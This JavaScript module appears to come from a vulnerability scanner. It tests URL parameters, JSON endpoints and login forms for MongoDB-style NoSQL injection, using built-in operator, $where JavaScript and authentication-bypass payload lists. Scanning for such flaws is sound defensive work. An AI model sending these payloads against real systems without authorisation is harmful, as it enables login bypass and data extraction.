/**
 * Reticle - NoSQL Injection Detection
 * Tests parameters for NoSQL injection (primarily MongoDB-style).
 * Detects authentication bypass, data extraction, and operator injection.
 */

const NoSQLInjection = (() => {
  let _running = false;
  let _aborted = false;

  // MongoDB operator injection payloads (JSON-based)
  const OPERATOR_PAYLOADS = [
    { payload: '{"$gt":""}', description: "Greater-than operator (always true)" },
    { payload: '{"$ne":""}', description: "Not-equal operator (always true)" },
    { payload: '{"$ne":null}', description: "Not-equal null" },
    { payload: '{"$gt":undefined}', description: "Greater-than undefined" },
    { payload: '{"$regex":".*"}', description: "Regex match-all" },
    { payload: '{"$exists":true}', description: "Field exists" },
    { payload: '{"$in":["admin","root","user"]}', description: "In-array match" },
    { payload: '{"$where":"1==1"}', description: "$where always-true" },
    { payload: '{"$or":[{},{"a":"a"}]}', description: "$or bypass" },
  ];

  // URL parameter-style payloads (query string injection)
  const PARAM_PAYLOADS = [
    // MongoDB operator injection via bracket notation
    { payload: "[$ne]=", description: "$ne empty (always true)" },
    { payload: "[$gt]=", description: "$gt empty (always true)" },
    { payload: "[$regex]=.*", description: "$regex match-all" },
    { payload: "[$exists]=true", description: "$exists true" },
    { payload: "[$nin][]=x", description: "$nin array" },
    { payload: "[$ne]=nonexistent_value_xyz", description: "$ne specific value" },

    // JavaScript injection in $where
    { payload: "';return true;var a='", description: "$where JS injection" },
    { payload: "1;return true", description: "$where return true" },
    { payload: "';sleep(5000);'", description: "$where sleep injection" },

    // Type confusion
    { payload: "true", description: "Boolean true" },
    { payload: "1", description: "Numeric 1 (truthy)" },
    { payload: "[]", description: "Empty array" },
    { payload: "{}", description: "Empty object" },
  ];

  // Auth bypass payloads (for login forms)
  const AUTH_BYPASS_PAYLOADS = [
    {
      username: '{"$gt":""}',
      password: '{"$gt":""}',
      description: "Both fields $gt (always true)",
    },
    {
      username: '{"$ne":"invalid"}',
      password: '{"$ne":"invalid"}',
      description: "Both fields $ne (always true)",
    },
    {
      username: "admin",
      password: '{"$gt":""}',
      description: "Known user + $gt password bypass",
    },
    {
      username: '{"$regex":"admin"}',
      password: '{"$gt":""}',
      description: "Regex username + $gt password",
    },
    {
      username: '{"$gt":""}',
      password: '{"$regex":".*"}',
      description: "$gt username + regex password",
    },
  ];

  // Error patterns indicating NoSQL backend
  const ERROR_PATTERNS = [
    /MongoError/i,
    /mongo.*exception/i,
    /BSON/i,
    /ObjectId/i,
    /mongoose/i,
    /CastError/i,
    /DocumentNotFoundError/i,
    /ValidationError.*path/i,
    /E11000.*duplicate/i,
    /\$where/i,
    /Cannot read property.*of null/i,
    /SyntaxError.*unexpected.*token/i,
    /CouchDB/i,
    /org\.apache\.couchdb/i,
  ];

  /**
   * Test a URL parameter for NoSQL injection.
   */
  async function testParameter(baseUrl, paramName, options = {}) {
    _running = true;
    _aborted = false;

    const results = {
      parameter: paramName,
      url: baseUrl,
      vulnerable: false,
      findings: [],
      tests: [],
    };

    // Get baseline
    const baseResp = await fetchResponse(baseUrl);
    if (!baseResp || _aborted) { _running = false; return results; }

    // Test bracket-notation operator payloads
    for (const entry of PARAM_PAYLOADS) {
      if (_aborted) break;

      // Inject as modified parameter name (e.g., username[$ne]=)
      const url = new URL(baseUrl);
      // Remove original param and add operator version
      const originalValue = url.searchParams.get(paramName) || "";
      url.searchParams.delete(paramName);

      let testUrl;
      if (entry.payload.startsWith("[")) {
        // Bracket notation: append to param name
        const rawUrl = url.toString() +
          (url.toString().includes("?") ? "&" : "?") +
          encodeURIComponent(paramName) + entry.payload;
        testUrl = rawUrl;
      } else {
        // Direct value injection
        url.searchParams.set(paramName, entry.payload);
        testUrl = url.toString();
      }

      const resp = await fetchResponse(testUrl);
      if (!resp) continue;

      const test = {
        payload: entry.payload,
        description: entry.description,
        statusCode: resp.status,
        size: resp.body.length,
        errorDetected: false,
        behaviorChange: false,
      };

      // Check for NoSQL error messages
      for (const pattern of ERROR_PATTERNS) {
        if (pattern.test(resp.body) && !pattern.test(baseResp.body)) {
          test.errorDetected = true;
          results.findings.push({
            severity: "high",
            category: "NoSQL Injection",
            title: `NoSQL error triggered in parameter: ${paramName}`,
            description: `A NoSQL database error was detected after injecting operators.`,
            url: baseUrl,
            evidence: `Payload: ${paramName}${entry.payload}\nError pattern: ${pattern}\nDescription: ${entry.description}`,
            module: "injection-nosql",
          });
          results.vulnerable = true;
          break;
        }
      }

      // Check for behavioral difference (operator injection working)
      const sizeDiff = Math.abs(resp.body.length - baseResp.body.length);
      const statusDiff = resp.status !== baseResp.status;

      if ((sizeDiff > 200 || statusDiff) && resp.body !== baseResp.body) {
        // $ne and $gt with always-true should return more/different data
        if (entry.description.includes("always true") || entry.description.includes("match-all")) {
          test.behaviorChange = true;
          results.findings.push({
            severity: "high",
            category: "NoSQL Injection",
            title: `NoSQL operator injection in parameter: ${paramName}`,
            description: `Always-true operator caused different response, indicating query manipulation.`,
            url: baseUrl,
            evidence: `Payload: ${paramName}${entry.payload}\nBaseline: ${baseResp.status} (${baseResp.body.length}B)\nInjected: ${resp.status} (${resp.body.length}B)\nDescription: ${entry.description}`,
            module: "injection-nosql",
          });
          results.vulnerable = true;
        }
      }

      results.tests.push(test);
      if (results.vulnerable) break;
      await sleep(200);
    }

    _running = false;
    return results;
  }

  /**
   * Test a JSON endpoint for NoSQL injection (POST with JSON body).
   */
  async function testJsonEndpoint(url, bodyTemplate, fieldName, options = {}) {
    _running = true;
    _aborted = false;

    const results = {
      url,
      field: fieldName,
      vulnerable: false,
      findings: [],
      tests: [],
    };

    const method = options.method || "POST";
    const headers = [{ name: "Content-Type", value: "application/json" }];

    // Get baseline with normal value
    const baseBody = JSON.parse(bodyTemplate);
    const baseResp = await sendJson(url, method, baseBody, headers);
    if (!baseResp || _aborted) { _running = false; return results; }

    // Test operator injection in JSON body
    for (const entry of OPERATOR_PAYLOADS) {
      if (_aborted) break;

      const testBody = JSON.parse(bodyTemplate);
      try {
        testBody[fieldName] = JSON.parse(entry.payload);
      } catch (e) {
        testBody[fieldName] = entry.payload;
      }

      const resp = await sendJson(url, method, testBody, headers);
      if (!resp) continue;

      const test = {
        payload: entry.payload,
        description: entry.description,
        statusCode: resp.status,
        size: resp.body.length,
      };

      // Check for errors
      for (const pattern of ERROR_PATTERNS) {
        if (pattern.test(resp.body) && !pattern.test(baseResp.body)) {
          test.errorDetected = true;
          results.vulnerable = true;
          results.findings.push({
            severity: "high",
            category: "NoSQL Injection",
            title: `NoSQL operator injection in JSON field: ${fieldName}`,
            description: `NoSQL error triggered via operator injection in request body.`,
            url,
            evidence: `Field: ${fieldName}\nPayload: ${entry.payload}\nDescription: ${entry.description}`,
            module: "injection-nosql",
          });
          break;
        }
      }

      // Behavioral change
      const sizeDiff = Math.abs(resp.body.length - baseResp.body.length);
      if (sizeDiff > 200 && resp.status !== 400 && resp.status !== 500) {
        if (entry.description.includes("always true") || entry.description.includes("match-all")) {
          test.behaviorChange = true;
          results.vulnerable = true;
          results.findings.push({
            severity: "critical",
            category: "NoSQL Injection",
            title: `NoSQL query manipulation in JSON field: ${fieldName}`,
            description: `Operator injection altered query results, confirming NoSQL injection.`,
            url,
            evidence: `Field: ${fieldName}\nPayload: ${entry.payload}\nBaseline size: ${baseResp.body.length}B\nInjected size: ${resp.body.length}B`,
            module: "injection-nosql",
          });
        }
      }

      results.tests.push(test);
      if (results.vulnerable) break;
      await sleep(200);
    }

    _running = false;
    return results;
  }

  /**
   * Test a login form for NoSQL authentication bypass.
   */
  async function testAuthBypass(url, usernameField, passwordField, options = {}) {
    _running = true;
    _aborted = false;

    const results = {
      url,
      vulnerable: false,
      findings: [],
      tests: [],
    };

    const method = options.method || "POST";
    const contentType = options.contentType || "application/json";
    const headers = [{ name: "Content-Type", value: contentType }];

    for (const entry of AUTH_BYPASS_PAYLOADS) {
      if (_aborted) break;

      let body;
      if (contentType.includes("json")) {
        const obj = {};
        try { obj[usernameField] = JSON.parse(entry.username); } catch (e) { obj[usernameField] = entry.username; }
        try { obj[passwordField] = JSON.parse(entry.password); } catch (e) { obj[passwordField] = entry.password; }
        body = JSON.stringify(obj);
      } else {
        body = `${encodeURIComponent(usernameField)}=${encodeURIComponent(entry.username)}&${encodeURIComponent(passwordField)}=${encodeURIComponent(entry.password)}`;
      }

      const resp = await sendRaw(url, method, body, headers);
      if (!resp) continue;

      const test = {
        username: entry.username,
        password: entry.password,
        description: entry.description,
        statusCode: resp.status,
        size: resp.body.length,
      };

      // Check for auth bypass indicators
      const isSuccess = resp.status >= 200 && resp.status < 400;
      const hasSession = resp.headers.some(
        (h) => h.name.toLowerCase() === "set-cookie" && /session|token|auth/i.test(h.value)
      );
      const hasSuccessContent = /welcome|dashboard|logged.?in|logout|profile/i.test(resp.body);
      const hasRedirect = resp.status >= 300 && resp.status < 400;

      if (hasSession || hasSuccessContent || (hasRedirect && !resp.headers.some(
        (h) => h.name.toLowerCase() === "location" && /login|error|fail/i.test(h.value)
      ))) {
        test.bypassed = true;
        results.vulnerable = true;
        results.findings.push({
          severity: "critical",
          category: "NoSQL Authentication Bypass",
          title: `NoSQL auth bypass on login form`,
          description: `Authentication was bypassed using NoSQL operator injection.`,
          url,
          evidence: `Username: ${entry.username}\nPassword: ${entry.password}\nDescription: ${entry.description}\nStatus: ${resp.status}`,
          module: "injection-nosql",
        });
      }

      results.tests.push(test);
      if (results.vulnerable) break;
      await sleep(500);
    }

    _running = false;
    return results;
  }

  async function fetchResponse(url) {
    try {
      const resp = await fetch(url, { credentials: "include", signal: AbortSignal.timeout(10000) });
      const body = await resp.text();
      return { status: resp.status, body };
    } catch (e) {
      return null;
    }
  }

  async function sendJson(url, method, body, headers) {
    return sendRaw(url, method, JSON.stringify(body), headers);
  }

  async function sendRaw(url, method, body, extraHeaders) {
    try {
      const headers = new Headers();
      (extraHeaders || []).forEach((h) => headers.set(h.name, h.value));
      const resp = await fetch(url, {
        method,
        headers,
        body,
        credentials: "include",
        redirect: "manual",
        signal: AbortSignal.timeout(10000),
      });
      const respBody = await resp.text();
      const respHeaders = [];
      resp.headers.forEach((value, name) => respHeaders.push({ name, value }));
      return { status: resp.status, body: respBody, headers: respHeaders };
    } catch (e) {
      return null;
    }
  }

  function isRunning() { return _running; }
  function abort() { _aborted = true; }
  function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

  return { testParameter, testJsonEndpoint, testAuthBypass, isRunning, abort };
})();
